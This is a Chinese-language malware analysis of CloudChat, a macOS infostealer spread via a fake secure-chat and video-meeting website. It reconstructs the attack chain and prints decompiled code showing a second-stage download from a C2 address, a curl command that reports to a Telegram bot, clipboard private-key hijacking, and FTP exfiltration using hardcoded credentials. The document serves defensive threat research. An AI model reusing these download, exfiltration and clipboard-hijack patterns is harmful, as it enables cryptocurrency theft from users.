# [事件] CloudChat搭建虚假安全社交与视频会议官网分发macOS磁盘映像窃取加密钱包并实时监控剪贴板案

* **攻击类型**：macOS 伪装音视频会议与加密社交客户端窃密木马（Info Stealer · 假官网与会议邀请社工分发 · 动态库加载窃密、浏览器扩展加密货币钱包收割、剪贴板地址替换劫持与 Telegram/FTP 双通道外泄）
* **活跃时间与地区**：2024 年 4 月 8 日由 Kandji 研究员首次公开披露，2025 年 1 月 1 日由 Objective-See 收录于《The Mac Malware of 2024》年度报告 · 面向全球 macOS 用户（样本内置地理位置检测逻辑，刻意规避感染位于中国的受害者）
* **涉事软件与样本**：伪装应用：`CloudChat`（`CloudChat.app/Contents/MacOS/CloudChat`）；核心恶意组件：`libCloudchat.dylib`（位于 `@executable_path/../Frameworks/libCloudchat.dylib`）、第二阶段 Go 窃密载荷 `.Safari_V8_config`（下载源：`http://45.77.179.89/static/clip`）；C2 与外泄通道：`45.77.179.89`、Telegram Bot API（`https://api.telegram.org/bot%s/sendMessage`）、FTP 服务器（`ftp://45.77.179.89/upload/encoun…`，内置凭据 `mars:LnW4BhIdjOsVZzK0`）；样本下载归档密码提示（Objective-See 样本库）：`infect3d`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：发送会议邀请与架设虚假安全社交官网引流

* **行为序列与强迫交互**：
  1. 攻击者搭建名为 `CloudChat` 的专属虚假官方网站，将该软件包装为兼具安全加密社交与视频通话功能的桌面应用程序。
  2. 在实际投毒中，攻击者向目标受害者发送虚假的会议邀请，声称必须使用指定的视频聊天客户端才能加入沟通，从而将受害者引流至 `CloudChat` 官网页面下载安装程序（该样本同时亦在 VirusTotal 被研究人员捕获）。
* **真实诱骗原话 / 界面文案**：

> **【虚假 CloudChat 官网宣传文案】**
> * "provides you with a safe social life service…chat with friends around the world and share your unique and interesting perspectives…use pictures and videos to share your life in the circle of friends or the world…let the world applaud you without worrying about privacy being leaked."（为您提供安全的社交生活服务……与世界各地的朋友聊天并分享您独特而有趣的观点……用图片和视频在朋友圈或全世界分享您的生活……让世界为您喝彩而无需担心隐私泄露。）
>
> **【原文转述话术】**
> * 攻击者向目标发送视频会议邀请，诱导受害者相信需要下载并运行所指定的视频聊天客户端应用程序才能完成沟通。

#### 阶段 2：下载运行伪装桌面端与地理位置规避检测

* **行为序列与强迫交互**：
  1. 受害者从官网下载并启动伪装客户端 `CloudChat.app/Contents/MacOS/CloudChat`。
  2. 主程序启动后，通过 Mach-O 加载命令加载恶意动态库 `@executable_path/../Frameworks/libCloudchat.dylib`。
  3. 恶意载荷首先执行地理位置检测（geolocation check），若判定受害者位于中国则主动规避感染；确认目标符合条件后，从远程服务器 `http://45.77.179.89/static/clip` 拉取第二阶段 Go 语言编译的窃密可执行文件，将其落地保存为隐藏文件 `.Safari_V8_config`，随后调用 `_os.chmod` 赋予可执行权限并通过 `_main.executeFileInBackground` 在后台静默启动。该家族不设置持久化自启动项（无 Persistence 机制）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：主机侦察与 Chrome 扩展加密货币钱包扫描打包

* **行为序列与强迫交互**：
  1. `.Safari_V8_config` 驻留后台后，调用 `_main.getHostnameAndUsername` 收集受感染 macOS 主机的主机名与当前用户名等基础环境信息，并经 `_main.sendTelegramNotification` 调用系统 `curl` 命令向攻击者控制的 Telegram 机器人发送上线通知。
  2. 随后，木马调用 `_main.copyAndCompressWalletPlugins` 专门搜索系统中以 Chrome 浏览器扩展形式安装的各类加密货币钱包插件数据，并调用 `_main.compressLogsdata` 将收集到的钱包插件及窃密日志打包压缩。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：后台实时监控剪贴板劫持私钥与 FTP/Telegram 双通道外泄

* **行为序列与强迫交互**：
  1. 木马启动 `_main.monitorClipboard` 持续循环读取系统剪贴板内容（借助开源库 `github.com/atotto/clipboard` 的 `readAll` 接口）。
  2. 每当检测到剪贴板新增内容时，调用 `_main.isValidPrivateKey` 判断其是否符合加密货币私钥格式；若匹配，则立即执行 `_main.replaceAddresses` 并通过 `clipboard.writeAll` 将剪贴板内容静默替换为攻击者预设控制的钱包地址或字符串，企图在受害者粘贴转账或导入时截获资产。
  3. 最终，`_main.uploadLogsdata` 调用系统 `curl` 命令行工具配合 `--ftp-create-dirs` 参数，使用硬编码凭据 `mars:LnW4BhIdjOsVZzK0` 将打包后的加密货币钱包与窃密归档上传至 `ftp://45.77.179.89/upload/encoun…`，完成 Telegram 通知与 FTP 传赃的双通道收割。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征
* **Mach-O 动态库依赖（`otool -l` 剖析）**：
  ```text
  % otool -l CloudChat.app/Contents/MacOS/CloudChat
  ...
  Load command 45
            cmd LC_LOAD_DYLIB
        cmdsize 80
           name @executable_path/../Frameworks/libCloudchat.dylib (offset 24)
     time stamp 2 Wed Dec 31 14:00:02 1969
        current version 0.0.0
  compatibility version 0.0.0
  ```
* **二阶段下载与后台执行逻辑（`libCloudchat.dylib` 反编译）**：
  ```c
  result = _main.downloadFile(..., "http://45.77.179.89/static/clip",);
  if (!result) {
      _os.chmod(...);
      _main.executeFileInBackground(...);
  }
  ```
* **`.Safari_V8_config` 核心 Go 符号表**：
  * `_main.monitorClipboard`
  * `_main.executeOnce`
  * `_main.getHostnameAndUsername`
  * `_main.copyAndCompressWalletPlugins`
  * `_main.compressLogsdata`
  * `_main.uploadLogsdata`
  * `_main.isValidPrivateKey`
  * `_main.replaceAddresses`
  * `_main.sendTelegramNotification`
* **Telegram 上线回传命令模板**：
  ```bash
  curl -m %d -s -X POST -H 'Content-Type: application/json' -d '%s' 'https://api.telegram.org/bot%s/sendMessage'
  ```
* **剪贴板实时监听与替换伪代码（反汇编还原）**：
  ```c
  while (true) {
      rax_1 = github.com/atotto/clipboard.readAll(...);
      ...
      if (main.isValidPrivateKey(...)) {
          main.replaceAddresses(...);
          github.com/atotto/clipboard.writeAll(...);
      }
  }
  ```
* **FTP 窃密上传逻辑与硬编码凭据（`main.uploadLogsdata`）**：
  ```c
  main.uploadLogsdata() {
      ...
      char* var_50 = "--ftp-create-dirs"
      char* var_30 = "mars:LnW4BhIdjOsVZzK0"
      void* var_20 = "ftp://45.77.179.89/upload/encoun…";
      ...
      os/exec.(*Cmd).Run(_os/exec.Command(..., "curl", ...));
  }
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [The Mac Malware of 2024: CloudChat Fake Video Meeting App Stealer](https://objective-see.org/blog/blog_0x7D.html)
